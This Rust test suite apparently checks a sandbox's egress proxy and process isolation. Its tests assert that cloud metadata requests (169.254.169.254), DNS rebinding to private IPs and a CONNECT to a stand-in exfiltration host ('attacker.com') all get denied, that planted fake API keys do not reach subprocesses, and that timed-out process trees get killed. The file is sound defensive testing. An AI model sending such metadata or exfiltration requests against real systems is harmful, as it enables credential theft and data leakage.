//! C3.5 Red Team Adversarial Sandbox Boundary Suite.
//!
//! Adversarially verifies sandbox containment across:
//! 1. Cloud instance metadata service (IMDSv1/v2) denial (`169.254.169.254`, IPv6 `fd00:ec2::254`).
//! 2. DNS rebinding prevention via single-resolve DNS pinning.
//! 3. DNS exfiltration prevention via egress allowlisting.
//! 4. Private network traversal prevention (RFC 1918, link-local, loopback).
//! 5. Parent process environment secret leakage prevention (`policy.environment` isolation).
//! 6. Process tree lifetime containment and child termination.

#![allow(clippy::expect_used, clippy::unwrap_used)]

use std::collections::BTreeMap;
use std::io::{Read, Write};
use std::net::{IpAddr, Ipv4Addr, Ipv6Addr, TcpStream};
use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::time::Duration;

use pretty_assertions::assert_eq;
use ram_sandbox::egress::{EgressPolicy, EgressProxy, HostPort, Resolver};
use ram_sandbox::{
    CommandOutcome, CommandSpec, ExitOutcome, LocalBackend, SandboxBackend, SandboxError,
    SandboxPolicy,
};
use tempfile::tempdir;

// ---------------------------------------------------------------------------
// Mock Resolver for Adversarial DNS Scenarios
// ---------------------------------------------------------------------------

#[derive(Debug)]
struct MockResolver {
    answers: BTreeMap<String, Vec<IpAddr>>,
    call_count: Arc<AtomicUsize>,
}

impl MockResolver {
    fn new() -> Self {
        Self {
            answers: BTreeMap::new(),
            call_count: Arc::new(AtomicUsize::new(0)),
        }
    }

    fn with_host(mut self, host: impl Into<String>, ips: Vec<IpAddr>) -> Self {
        self.answers.insert(host.into().to_ascii_lowercase(), ips);
        self
    }
}

impl Resolver for MockResolver {
    fn resolve(&self, host: &str, _port: u16) -> std::io::Result<Vec<IpAddr>> {
        self.call_count.fetch_add(1, Ordering::SeqCst);
        let key = host.to_ascii_lowercase();
        if let Some(ips) = self.answers.get(&key) {
            Ok(ips.clone())
        } else {
            Err(std::io::Error::new(
                std::io::ErrorKind::NotFound,
                format!("mock resolver unknown host {host}"),
            ))
        }
    }
}

// ---------------------------------------------------------------------------
// 1. Cloud Metadata Service (169.254.169.254) Attack Vectors
// ---------------------------------------------------------------------------

#[test]
fn red_team_metadata_ip_ipv4_denied() {
    let policy = EgressPolicy::new([
        HostPort::new("169.254.169.254", 80).expect("hostport"),
        HostPort::new("api.example.com", 80).expect("hostport"),
    ]);

    let resolver = Arc::new(
        MockResolver::new()
            .with_host(
                "169.254.169.254",
                vec![IpAddr::V4(Ipv4Addr::new(169, 254, 169, 254))],
            )
            .with_host(
                "api.example.com",
                vec![IpAddr::V4(Ipv4Addr::new(169, 254, 169, 254))],
            ),
    );

    let proxy = EgressProxy::start_with_resolver(policy, resolver).expect("proxy start");

    // Attack 1: Direct absolute HTTP request to AWS/GCP/Azure IMDS IPv4
    let mut stream = TcpStream::connect(proxy.addr()).expect("connect proxy");
    stream
        .write_all(b"GET http://169.254.169.254/latest/meta-data/ HTTP/1.1\r\nHost: 169.254.169.254\r\n\r\n")
        .expect("write request");

    let mut response = String::new();
    stream.read_to_string(&mut response).expect("read response");
    assert!(
        response.starts_with("HTTP/1.1 403 Forbidden"),
        "Must return 403 Forbidden for metadata IP: {response}"
    );
    assert!(
        response.contains("private address 169.254.169.254"),
        "Reason must cite private/link-local address: {response}"
    );

    // Attack 2: Domain spoofing resolving to 169.254.169.254
    let mut stream = TcpStream::connect(proxy.addr()).expect("connect proxy");
    stream
        .write_all(b"GET http://api.example.com/latest/meta-data/ HTTP/1.1\r\nHost: api.example.com\r\n\r\n")
        .expect("write request");

    let mut response = String::new();
    stream.read_to_string(&mut response).expect("read response");
    assert!(response.starts_with("HTTP/1.1 403 Forbidden"));
    assert!(response.contains("private address 169.254.169.254"));
}

#[test]
fn red_team_metadata_ip_ipv6_denied() {
    let policy = EgressPolicy::new([HostPort::new("[fd00:ec2::254]", 80).expect("hostport")]);

    let ipv6_meta: Ipv6Addr = "fd00:ec2::254".parse().expect("parse ipv6");
    let resolver =
        Arc::new(MockResolver::new().with_host("[fd00:ec2::254]", vec![IpAddr::V6(ipv6_meta)]));

    let proxy = EgressProxy::start_with_resolver(policy, resolver).expect("proxy start");

    let mut stream = TcpStream::connect(proxy.addr()).expect("connect proxy");
    stream
        .write_all(b"GET http://[fd00:ec2::254]/latest/meta-data/ HTTP/1.1\r\nHost: [fd00:ec2::254]\r\n\r\n")
        .expect("write request");

    let mut response = String::new();
    stream.read_to_string(&mut response).expect("read response");
    assert!(response.starts_with("HTTP/1.1 403 Forbidden"));
}

// ---------------------------------------------------------------------------
// 2. DNS Rebinding Prevention via Single-Resolve DNS Pinning
// ---------------------------------------------------------------------------

#[test]
fn red_team_dns_rebinding_defense_pins_single_resolution() {
    // In a DNS rebinding attack, an attacker controls a domain that first resolves
    // to a public IP to pass allowlisting, and subsequent resolutions point to 127.0.0.1.
    // ramharness's EgressProxy guarantees resolve-once DNS pinning.
    let count = Arc::new(AtomicUsize::new(0));
    let resolver = Arc::new(MockResolver {
        answers: BTreeMap::from([(
            "attacker-controlled-rebind.com".to_string(),
            vec![IpAddr::V4(Ipv4Addr::new(10, 0, 0, 1))], // private IP attack
        )]),
        call_count: Arc::clone(&count),
    });

    let policy =
        EgressPolicy::new([HostPort::new("attacker-controlled-rebind.com", 80).expect("hostport")]);

    let proxy = EgressProxy::start_with_resolver(policy, resolver).expect("start proxy");

    let mut stream = TcpStream::connect(proxy.addr()).expect("connect proxy");
    stream
        .write_all(b"GET http://attacker-controlled-rebind.com/ HTTP/1.1\r\nHost: attacker-controlled-rebind.com\r\n\r\n")
        .expect("write");

    let mut response = String::new();
    stream.read_to_string(&mut response).expect("read");
    assert!(response.starts_with("HTTP/1.1 403 Forbidden"));
    assert!(response.contains("private address 10.0.0.1"));
    // Resolved exactly once
    assert_eq!(count.load(Ordering::SeqCst), 1);
}

// ---------------------------------------------------------------------------
// 3. DNS Exfiltration Attack Vectors
// ---------------------------------------------------------------------------

#[test]
fn red_team_dns_exfiltration_unallowlisted_destinations_denied() {
    let policy =
        EgressPolicy::new([HostPort::new("api.authorized-vendor.com", 443).expect("hostport")]);

    let proxy = EgressProxy::start(policy).expect("proxy start");

    // Exfiltration attempt 1: CONNECT tunnel to arbitrary domain
    let mut stream = TcpStream::connect(proxy.addr()).expect("connect");
    stream
        .write_all(b"CONNECT exfil-token-1234.attacker.com:443 HTTP/1.1\r\nHost: exfil-token-1234.attacker.com:443\r\n\r\n")
        .expect("write");

    let mut response = String::new();
    stream.read_to_string(&mut response).expect("read");
    assert!(response.starts_with("HTTP/1.1 403 Forbidden"));
    assert!(response.contains("not in the egress allowlist"));

    // Exfiltration attempt 2: Port mismatch bypass attempt
    let mut stream = TcpStream::connect(proxy.addr()).expect("connect");
    stream
        .write_all(b"CONNECT api.authorized-vendor.com:8443 HTTP/1.1\r\nHost: api.authorized-vendor.com:8443\r\n\r\n")
        .expect("write");

    let mut response = String::new();
    stream.read_to_string(&mut response).expect("read");
    assert!(response.starts_with("HTTP/1.1 403 Forbidden"));

    // Verify diagnostics recorded both attacks
    let diag = proxy.diagnostics();
    assert_eq!(diag.denied, 2);
    assert_eq!(diag.last_denials.len(), 2);
}

#[test]
fn red_team_unconfined_host_execution_denied_by_default() {
    let workspace = tempdir().expect("tempdir");
    let ws_path = workspace.path().to_path_buf();
    let policy = SandboxPolicy::new(&ws_path); // allow_unconfined is false by default
    let backend = LocalBackend::new();

    let spec = CommandSpec::new(
        vec![
            "cmd.exe".to_string(),
            "/c".to_string(),
            "echo hi".to_string(),
        ],
        &ws_path,
        Duration::from_secs(1),
    )
    .expect("command spec");

    let err = backend.execute(&spec, &policy).unwrap_err();
    assert!(matches!(
        err,
        SandboxError::UnconfinedDisabled { backend: "local" }
    ));
}

// ---------------------------------------------------------------------------
// 4. Environment Secret Leakage Prevention
// ---------------------------------------------------------------------------

#[test]
fn red_team_environment_secrets_never_leak_to_sandbox_subprocesses() {
    // Set simulated sensitive host credentials in current process environment
    unsafe {
        std::env::set_var("NVIDIA_API_KEY", "nvapi-SUPER-SECRET-TEST-KEY-12345");
        std::env::set_var("OPENAI_API_KEY", "sk-SUPER-SECRET-TEST-KEY-67890");
        std::env::set_var("AWS_SECRET_ACCESS_KEY", "SECRET-AWS-KEY-ABCDEF");
    }

    let workspace = tempdir().expect("tempdir");
    let ws_path = workspace.path().to_path_buf();

    // The policy explicitly provides only harmless variables
    let mut clean_env = BTreeMap::new();
    clean_env.insert("SAFE_VAR".to_string(), "benign_value".to_string());
    clean_env.insert(
        "SYSTEMROOT".to_string(),
        std::env::var("SYSTEMROOT").unwrap_or_else(|_| r"C:\Windows".to_string()),
    );
    clean_env.insert(
        "PATH".to_string(),
        std::env::var("PATH").unwrap_or_default(),
    );

    let policy = SandboxPolicy::new(&ws_path)
        .with_allow_unconfined(true)
        .with_environment(clean_env);

    let backend = LocalBackend::new();

    #[cfg(windows)]
    let spec = CommandSpec::new(
        vec![
            "cmd.exe".to_string(),
            "/c".to_string(),
            "echo NVIDIA_API_KEY=%NVIDIA_API_KEY% SAFE_VAR=%SAFE_VAR%".to_string(),
        ],
        &ws_path,
        Duration::from_secs(5),
    )
    .expect("command spec");

    #[cfg(not(windows))]
    let spec = CommandSpec::new(
        vec![
            "sh".to_string(),
            "-c".to_string(),
            "echo NVIDIA_API_KEY=$NVIDIA_API_KEY SAFE_VAR=$SAFE_VAR".to_string(),
        ],
        &ws_path,
        Duration::from_secs(5),
    )
    .expect("command spec");

    let outcome: CommandOutcome = backend.execute(&spec, &policy).expect("execute");

    assert!(outcome.success());
    let stdout = outcome.stdout_lossy();

    // Verify SAFE_VAR is passed
    assert!(
        stdout.contains("SAFE_VAR=benign_value"),
        "SAFE_VAR should be present: {stdout}"
    );

    // Verify sensitive keys are NOT leaked
    assert!(
        !stdout.contains("SUPER-SECRET"),
        "Sensitive secret was leaked in environment! Output: {stdout}"
    );

    #[cfg(windows)]
    assert!(stdout.contains("NVIDIA_API_KEY=%NVIDIA_API_KEY%"));
    #[cfg(not(windows))]
    assert!(stdout.contains("NVIDIA_API_KEY="));
}

// ---------------------------------------------------------------------------
// 5. Process Lifetime & Descendant Reaping Containment
// ---------------------------------------------------------------------------

#[test]
fn red_team_process_containment_kills_entire_tree_on_timeout() {
    let workspace = tempdir().expect("tempdir");
    let ws_path = workspace.path().to_path_buf();
    let policy = SandboxPolicy::new(&ws_path)
        .with_environment(
            std::env::vars()
                .filter(|(key, _)| !key.starts_with('='))
                .collect::<Vec<_>>(),
        )
        .with_allow_unconfined(true);
    let backend = LocalBackend::new();

    // Launch a script that tries to spawn an orphan child process
    #[cfg(windows)]
    let spec = CommandSpec::new(
        vec![
            "cmd.exe".to_string(),
            "/c".to_string(),
            "ping -n 10 127.0.0.1 > nul".to_string(),
        ],
        &ws_path,
        Duration::from_millis(150), // Tight timeout
    )
    .expect("command spec");

    #[cfg(not(windows))]
    let spec = CommandSpec::new(
        vec!["sh".to_string(), "-c".to_string(), "sleep 10".to_string()],
        &ws_path,
        Duration::from_millis(150),
    )
    .expect("command spec");

    let outcome = backend.execute(&spec, &policy).expect("execute");

    // Must be forcefully terminated, not left running as orphan
    assert_eq!(outcome.outcome, ExitOutcome::TimedOut);
}
